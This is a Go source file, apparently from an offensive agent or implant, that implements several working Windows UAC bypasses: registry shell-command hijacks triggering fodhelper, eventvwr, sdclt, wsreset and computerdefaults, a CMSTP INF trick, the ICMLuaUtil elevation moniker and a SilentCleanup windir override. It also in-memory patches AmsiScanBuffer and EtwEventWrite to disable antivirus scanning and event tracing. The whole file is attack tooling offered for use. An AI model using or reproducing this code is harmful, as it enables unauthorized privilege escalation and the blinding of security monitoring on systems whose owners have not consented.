//go:build windows
// +build windows

package main

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows/registry"
)

// Windows registry keys used by the shell-hijack methods.
const (
	uacKeyMSSettings     = `Software\Classes\ms-settings\shell\open\command`
	uacKeyMscfile        = `Software\Classes\mscfile\shell\open\command`
	uacKeyAppPathControl = `Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe`
	uacKeyAppXStore      = `Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\shell\open\command`
	uacKeyEnvironment    = `Environment`
	uacKeyDelegateExec   = "DelegateExecute"
)

// uacRegistryAccess targets the 64-bit view so a 32-bit agent writes the key
// the 64-bit auto-elevated trigger actually reads.
const uacRegistryAccess = registry.ALL_ACCESS | registry.WOW64_64KEY

// uacWindowsBuildNumber returns the real Windows build via RtlGetVersion
// (GetVersionEx lies about the build on Windows 8.1+ without a manifest).
// A zero result means the version could not be read and disables only the
// build-range gate.
func uacWindowsBuildNumber() uint32 {
	ntdll := syscall.NewLazyDLL("ntdll.dll")
	proc := ntdll.NewProc("RtlGetVersion")
	type osVersionInfoEx struct {
		OSVersionInfoSize uint32
		MajorVersion      uint32
		MinorVersion      uint32
		BuildNumber       uint32
		PlatformID        uint32
		CSDVersion        [128]uint16
		ServicePackMajor  uint16
		ServicePackMinor  uint16
		SuiteMask         uint16
		ProductType       byte
		Reserved          byte
	}
	info := &osVersionInfoEx{}
	info.OSVersionInfoSize = uint32(unsafe.Sizeof(*info))
	ret, _, _ := proc.Call(uintptr(unsafe.Pointer(info)))
	if ret != 0 {
		return 0
	}
	return info.BuildNumber
}

// uacUTF16Bytes encodes s as REG_SZ data (UTF-16LE with a terminating NUL).
func uacUTF16Bytes(s string) []byte {
	u := utf16.Encode([]rune(s))
	u = append(u, 0)
	out := make([]byte, len(u)*2)
	for i, v := range u {
		out[i*2] = byte(v)
		out[i*2+1] = byte(v >> 8)
	}
	return out
}

// uacRawSetValue writes a registry value with an explicit type so a backup of
// any type can be restored verbatim.
func uacRawSetValue(k registry.Key, name string, typ uint32, data []byte) error {
	p, err := syscall.UTF16PtrFromString(name)
	if err != nil {
		return err
	}
	proc := syscall.NewLazyDLL("advapi32.dll").NewProc("RegSetValueExW")
	var dataPtr uintptr
	if len(data) == 0 {
		r1, _, _ := proc.Call(uintptr(k), uintptr(unsafe.Pointer(p)), 0, uintptr(typ), 0, 0)
		if r1 != 0 {
			return syscall.Errno(r1)
		}
		return nil
	}
	dataPtr = uintptr(unsafe.Pointer(&data[0]))
	r1, _, _ := proc.Call(uintptr(k), uintptr(unsafe.Pointer(p)), 0, uintptr(typ), dataPtr, uintptr(len(data)))
	if r1 != 0 {
		return syscall.Errno(r1)
	}
	return nil
}

// uacReadRaw reads a registry value's raw type and data.
func uacReadRaw(k registry.Key, name string) (data []byte, typ uint32, exists bool, err error) {
	buf := make([]byte, 256)
	for {
		n, t, e := k.GetValue(name, buf)
		if e == nil {
			return buf[:n], t, true, nil
		}
		if e == registry.ErrShortBuffer && n > len(buf) {
			buf = make([]byte, n)
			continue
		}
		if e == registry.ErrNotExist {
			return nil, 0, false, nil
		}
		return nil, 0, false, e
	}
}

// uacRegBackup records the previous state of every value and key prefix a
// method touches, so cleanup restores what was there before instead of
// deleting a value the operator's own profile already had.
type uacRegBackup struct {
	path        string
	key         registry.Key
	createdKeys []string // relative to HKCU, outermost first
	values      map[string]struct {
		typ    uint32
		data   []byte
		exists bool
	}
}

// uacBeginHijack opens (creating if needed) the target key and remembers
// which key levels it had to create.
func uacBeginHijack(path string) (*uacRegBackup, error) {
	b := &uacRegBackup{path: path, values: map[string]struct {
		typ    uint32
		data   []byte
		exists bool
	}{}}
	parts := strings.Split(path, `\`)
	for i := 1; i <= len(parts); i++ {
		prefix := strings.Join(parts[:i], `\`)
		probe, err := registry.OpenKey(registry.CURRENT_USER, prefix, registry.READ|registry.WOW64_64KEY)
		if err == nil {
			_ = probe.Close()
			continue
		}
		if err == registry.ErrNotExist {
			b.createdKeys = append(b.createdKeys, prefix)
			continue
		}
		return nil, err
	}
	key, _, err := registry.CreateKey(registry.CURRENT_USER, path, uacRegistryAccess)
	if err != nil {
		return nil, err
	}
	b.key = key
	return b, nil
}

// remember snapshots a value before the caller overwrites or deletes it.
func (b *uacRegBackup) remember(name string) error {
	if _, seen := b.values[name]; seen {
		return nil
	}
	data, typ, exists, err := uacReadRaw(b.key, name)
	if err != nil {
		return err
	}
	b.values[name] = struct {
		typ    uint32
		data   []byte
		exists bool
	}{typ: typ, data: data, exists: exists}
	return nil
}

// setString remembers the previous value then writes value as REG_SZ.
func (b *uacRegBackup) setString(name, value string) error {
	if err := b.remember(name); err != nil {
		return err
	}
	return uacRawSetValue(b.key, name, registry.SZ, uacUTF16Bytes(value))
}

// restore puts every remembered value back (or deletes values that did not
// exist before) and removes the key levels this call created.
func (b *uacRegBackup) restore() error {
	var firstErr error
	for name, prev := range b.values {
		var err error
		if prev.exists {
			err = uacRawSetValue(b.key, name, prev.typ, prev.data)
		} else {
			err = b.key.DeleteValue(name)
			if err == registry.ErrNotExist {
				err = nil
			}
		}
		if err != nil && firstErr == nil {
			firstErr = fmt.Errorf("restore value %q: %w", name, err)
		}
	}
	_ = b.key.Close()
	for i := len(b.createdKeys) - 1; i >= 0; i-- {
		if err := registry.DeleteKey(registry.CURRENT_USER, b.createdKeys[i]); err != nil && err != registry.ErrNotExist {
			if firstErr == nil {
				firstErr = fmt.Errorf("delete created key %q: %w", b.createdKeys[i], err)
			}
		}
	}
	return firstErr
}

// uacRunTrigger starts a trigger binary hidden, gives the shell time to pick
// up the hijacked command, then ends the trigger if it is still running.
func uacRunTrigger(delay time.Duration, name string, args ...string) error {
	cmd := newHiddenCmd(name, args...)
	if err := cmd.Start(); err != nil {
		return err
	}
	time.Sleep(delay)
	_ = cmd.Process.Kill()
	_ = cmd.Wait()
	return nil
}

// uacShellHijack is the shared registry-hijack flow used by fodhelper,
// computerdefaults and (with DelegateExecute) wsreset: set the command
// values, run the auto-elevated trigger, restore the previous state.
func uacShellHijack(name, keyPath, trigger string, args []string, payload string, delegateExecute bool, delay time.Duration) (string, error) {
	b, err := uacBeginHijack(keyPath)
	if err != nil {
		return "", fmt.Errorf("%s: open hijack key: %v", name, err)
	}
	if delegateExecute {
		if err := b.setString(uacKeyDelegateExec, ""); err != nil {
			_ = b.restore()
			return "", fmt.Errorf("%s: set DelegateExecute: %v", name, err)
		}
	}
	if err := b.setString("", payload); err != nil {
		_ = b.restore()
		return "", fmt.Errorf("%s: set command: %v", name, err)
	}
	runErr := uacRunTrigger(delay, trigger, args...)
	restoreErr := b.restore()
	if runErr != nil {
		if restoreErr != nil {
			return "", fmt.Errorf("%s: trigger spawn failed: %v (hijack restore also failed: %v)", name, runErr, restoreErr)
		}
		return "", fmt.Errorf("%s: trigger spawn failed (hijack restored): %v", name, runErr)
	}
	if restoreErr != nil {
		return fmt.Sprintf("%s: UAC bypass executed (hijack cleanup failed: %v)", name, restoreErr), nil
	}
	return name + ": UAC bypass executed", nil
}

// uacDiskCleanup overrides the current user's windir environment variable so
// the built-in SilentCleanup scheduled task resolves %windir%\system32\cleanmgr.exe
// to the operator's payload, runs the task, then restores the variable.
func uacDiskCleanup(payload string, build uint32) (string, error) {
	b, err := uacBeginHijack(uacKeyEnvironment)
	if err != nil {
		return "", fmt.Errorf("disk_cleanup: open Environment key: %v", err)
	}
	value := uacDiskCleanupEnvValue(payload, build)
	if err := b.setString("windir", value); err != nil {
		_ = b.restore()
		return "", fmt.Errorf("disk_cleanup: set windir: %v", err)
	}
	uacBroadcastEnvChange()
	systemRoot := os.Getenv("SystemRoot")
	if systemRoot == "" {
		systemRoot = `C:\Windows`
	}
	schtasks := filepath.Join(systemRoot, "System32", "schtasks.exe")
	out, runErr := newHiddenCmd(schtasks, "/Run", "/TN", `\Microsoft\Windows\DiskCleanup\SilentCleanup`).CombinedOutput()
	restoreErr := b.restore()
	if restoreErr == nil {
		uacBroadcastEnvChange()
	}
	if runErr != nil {
		msg := strings.TrimSpace(string(out))
		if restoreErr != nil {
			return "", fmt.Errorf("disk_cleanup: run SilentCleanup task failed: %v %s (windir restore also failed: %v)", runErr, msg, restoreErr)
		}
		return "", fmt.Errorf("disk_cleanup: run SilentCleanup task failed: %v %s", runErr, msg)
	}
	if restoreErr != nil {
		return fmt.Sprintf("disk_cleanup: UAC bypass task started (windir cleanup failed: %v)", restoreErr), nil
	}
	return "disk_cleanup: UAC bypass task started", nil
}

// uacBroadcastEnvChange tells Explorer/top-level windows that the environment
// block changed; bounded wait, result ignored.
func uacBroadcastEnvChange() {
	user32 := syscall.NewLazyDLL("user32.dll")
	proc := user32.NewProc("SendMessageTimeoutW")
	param, _ := syscall.UTF16PtrFromString("Environment")
	var result uintptr
	const (
		hwndBroadcast   = 0xffff
		wmSettingChange = 0x001A
		smtoAbortIfHung = 0x0002
	)
	proc.Call(hwndBroadcast, wmSettingChange, 0, uintptr(unsafe.Pointer(param)), smtoAbortIfHung, 1000, uintptr(unsafe.Pointer(&result)))
}

// uacGUID mirrors the Windows GUID layout for ole32 calls.
type uacGUID struct {
	Data1 uint32
	Data2 uint16
	Data3 uint16
	Data4 [8]byte
}

func uacGUIDFromString(s string) (uacGUID, error) {
	var g uacGUID
	ole32 := syscall.NewLazyDLL("ole32.dll")
	p, err := syscall.UTF16PtrFromString(s)
	if err != nil {
		return g, err
	}
	hr, _, _ := ole32.NewProc("CLSIDFromString").Call(uintptr(unsafe.Pointer(p)), uintptr(unsafe.Pointer(&g)))
	if int32(uint32(hr)) < 0 {
		return g, fmt.Errorf("CLSIDFromString(%s) failed: 0x%08X", s, uint32(hr))
	}
	return g, nil
}

// uacBindOpts3 is BIND_OPTS3 from objidl.h: cbStruct, grfFlags, grfMode,
// dwTickCountDeadline, dwTrackFlags, dwClassContext, locale, pServerInfo, hwnd.
type uacBindOpts3 struct {
	cbStruct            uint32
	grfFlags            uint32
	grfMode             uint32
	dwTickCountDeadline uint32
	dwTrackFlags        uint32
	dwClassContext      uint32
	locale              uint32
	pServerInfo         uintptr
	hwnd                uintptr
}

// uacCMSTPLUA runs payload through the elevated ICMLuaUtil COM interface
// (UACME #41): CoGetObject with the "Elevation:Administrator!new:" moniker
// for CLSID {3E5FC7F9-9A51-4367-9063-A120244FBEC7}, then vtable slot 9
// (ShellExec) with lpFile=payload. Returns the HRESULT result.
func uacCMSTPLUA(payload string) (string, error) {
	const (
		clsidCMSTPLUA   = "{3E5FC7F9-9A51-4367-9063-A120244FBEC7}"
		iidICMLuaUtil   = "{6EDD6D74-C007-4E75-B76A-E5740995E24C}"
		clsidLocalSrv   = 4 // CLSCTX_LOCAL_SERVER
		swShow          = 5 // SW_SHOW
		vtblShellExecAt = 9 // behind QueryInterface, AddRef, Release + 6 methods
		vtblReleaseAt   = 2
	)
	iid, err := uacGUIDFromString(iidICMLuaUtil)
	if err != nil {
		return "", fmt.Errorf("cmstplua: %v", err)
	}
	ole32 := syscall.NewLazyDLL("ole32.dll")
	coInit := ole32.NewProc("CoInitializeEx")
	coUninit := ole32.NewProc("CoUninitialize")
	coGetObject := ole32.NewProc("CoGetObject")

	hrInit, _, _ := coInit.Call(0, 2) // COINIT_APARTMENTTHREADED
	if hrInit == 0 || hrInit == 1 {
		defer coUninit.Call()
	}
	moniker, _ := syscall.UTF16PtrFromString("Elevation:Administrator!new:" + clsidCMSTPLUA)
	opts := uacBindOpts3{cbStruct: uint32(unsafe.Sizeof(uacBindOpts3{})), dwClassContext: clsidLocalSrv}
	var obj uintptr
	hr, _, _ := coGetObject.Call(
		uintptr(unsafe.Pointer(moniker)),
		uintptr(unsafe.Pointer(&opts)),
		uintptr(unsafe.Pointer(&iid)),
		uintptr(unsafe.Pointer(&obj)),
	)
	if int32(uint32(hr)) < 0 || obj == 0 {
		return "", fmt.Errorf("cmstplua: CoGetObject(Elevation:Administrator!new:%s) failed: 0x%08X", clsidCMSTPLUA, uint32(hr))
	}
	vtable := *(*[10]uintptr)(unsafe.Pointer(obj))
	filePtr, _ := syscall.UTF16PtrFromString(payload)
	execHR, _, _ := syscall.SyscallN(vtable[vtblShellExecAt],
		obj,
		uintptr(unsafe.Pointer(filePtr)),
		0, // lpParameters
		0, // lpDirectory
		0, // fMask = SEE_MASK_DEFAULT
		swShow,
	)
	syscall.SyscallN(vtable[vtblReleaseAt], obj)
	if int32(uint32(execHR)) < 0 {
		return "", fmt.Errorf("cmstplua: ICMLuaUtil::ShellExec failed: 0x%08X", uint32(execHR))
	}
	return fmt.Sprintf("cmstplua: UAC bypass executed (ICMLuaUtil::ShellExec HRESULT=0x%08X)", uint32(execHR)), nil
}

func uacBypass(method, payload string) (string, error) {
	if payload == "" {
		exe, err := os.Executable()
		if err != nil {
			return "", fmt.Errorf("uac_bypass: failed to get executable path: %v", err)
		}
		payload = exe
	}
	if err := uacPayloadSafe(payload); err != nil {
		return "", fmt.Errorf("uac_bypass: %v", err)
	}
	build := uacWindowsBuildNumber()
	spec, err := uacMethodPlan(method, build)
	if err != nil {
		return "", err
	}
	switch spec.Name {
	case "eventvwr":
		return uacShellHijack("eventvwr", uacKeyMscfile, "eventvwr.exe", nil, payload, false, 4*time.Second)
	case "fodhelper":
		return uacShellHijack("fodhelper", uacKeyMSSettings, "fodhelper.exe", nil, payload, true, 3*time.Second)
	case "computerdefaults":
		return uacShellHijack("computerdefaults", uacKeyMSSettings, "computerdefaults.exe", nil, payload, true, 3*time.Second)
	case "sdclt":
		return uacShellHijack("sdclt", uacKeyAppPathControl, "sdclt.exe", []string{"/KickOffElevation"}, payload, false, 3*time.Second)
	case "cmstp":
		return uacBypassCMSTP(payload)
	case "cmstplua":
		return uacCMSTPLUA(payload)
	case "wsreset":
		if strings.Contains(payload, `"`) {
			return "", fmt.Errorf(`wsreset: payload must not contain '"'`)
		}
		systemRoot := os.Getenv("SystemRoot")
		if systemRoot == "" {
			systemRoot = `C:\Windows`
		}
		// The shell open command is a command line; cmd /c start launches the
		// payload elevated. The empty "" title keeps a quoted path from being
		// treated as the window title.
		command := fmt.Sprintf(`%s\system32\cmd.exe /c start "" "%s"`, systemRoot, payload)
		return uacShellHijack("wsreset", uacKeyAppXStore, "WSReset.exe", nil, command, true, 5*time.Second)
	case "disk_cleanup":
		return uacDiskCleanup(payload, build)
	default:
		return "", fmt.Errorf("uac_bypass: method %q is not implemented on Windows", spec.Name)
	}
}

func uacBypassCMSTP(payload string) (string, error) {
	tmpDir := os.Getenv("TEMP")
	if tmpDir == "" {
		tmpDir = "C:\\Windows\\Temp"
	}
	infPath := filepath.Join(tmpDir, "forgeuac.inf")

	infContent := []byte("[version]\r\nSignature=$chicago$\r\nAdvancedINF=2.5\r\n\r\n[DefaultInstall]\r\nRunPreSetupCommands=" + payload + "\r\n")
	if err := os.WriteFile(infPath, infContent, 0600); err != nil {
		return "", fmt.Errorf("cmstp: write inf failed: %v", err)
	}
	defer os.Remove(infPath)

	cmd2 := exec.Command("cmstp.exe", "/au", infPath)
	applyHideWindow(cmd2)
	if err := cmd2.Start(); err != nil {
		return "", fmt.Errorf("cmstp: trigger spawn failed: %v", err)
	}
	time.Sleep(3 * time.Second)

	return "cmstp: UAC bypass executed", nil
}

func amsiBypass() string {
	if !patchAMSI {
		return "AMSI bypass: disabled by EDR strategy"
	}
	k32 := syscall.NewLazyDLL("kernel32.dll")
	getModuleHandle := k32.NewProc("GetModuleHandleW")
	getProcAddress := k32.NewProc("GetProcAddress")
	virtualProtect := k32.NewProc("VirtualProtect")

	namePtr, _ := syscall.UTF16PtrFromString("amsi.dll")
	hMod, _, _ := getModuleHandle.Call(uintptr(unsafe.Pointer(namePtr)))
	if hMod == 0 {
		return "AMSI bypass: amsi.dll not loaded (no patch needed)"
	}

	procName := append([]byte("AmsiScanBuffer"), 0)
	procAddr, _, _ := getProcAddress.Call(hMod, uintptr(unsafe.Pointer(&procName[0])))
	if procAddr == 0 {
		return "AMSI bypass: AmsiScanBuffer not found"
	}

	patch := []byte{0xB8, 0x01, 0x00, 0x00, 0x00, 0xC3}

	var oldProtect uint32
	ret, _, _ := virtualProtect.Call(procAddr, uintptr(len(patch)), 0x40, uintptr(unsafe.Pointer(&oldProtect)))
	if ret == 0 {
		return "AMSI bypass: VirtualProtect failed"
	}

	for i := 0; i < len(patch); i++ {
		*(*byte)(unsafe.Pointer(procAddr + uintptr(i))) = patch[i]
	}

	return "AMSI bypass: AmsiScanBuffer patched → always returns AMSI_RESULT_CLEAN"
}

func etwBypass() string {
	if !patchETW {
		return "ETW bypass: disabled by EDR strategy"
	}
	k32 := syscall.NewLazyDLL("kernel32.dll")
	getModuleHandle := k32.NewProc("GetModuleHandleW")
	getProcAddress := k32.NewProc("GetProcAddress")
	virtualProtect := k32.NewProc("VirtualProtect")

	namePtr, _ := syscall.UTF16PtrFromString("ntdll.dll")
	hMod, _, _ := getModuleHandle.Call(uintptr(unsafe.Pointer(namePtr)))
	if hMod == 0 {
		return "ETW bypass: ntdll.dll not loaded"
	}

	procName := append([]byte("EtwEventWrite"), 0)
	procAddr, _, _ := getProcAddress.Call(hMod, uintptr(unsafe.Pointer(&procName[0])))
	if procAddr == 0 {
		return "ETW bypass: EtwEventWrite not found"
	}

	patch := []byte{0xC3}

	var oldProtect uint32
	ret, _, _ := virtualProtect.Call(procAddr, uintptr(len(patch)), 0x40, uintptr(unsafe.Pointer(&oldProtect)))
	if ret == 0 {
		return "ETW bypass: VirtualProtect failed"
	}

	*(*byte)(unsafe.Pointer(procAddr)) = patch[0]

	return "ETW bypass: EtwEventWrite patched → returns immediately"
}
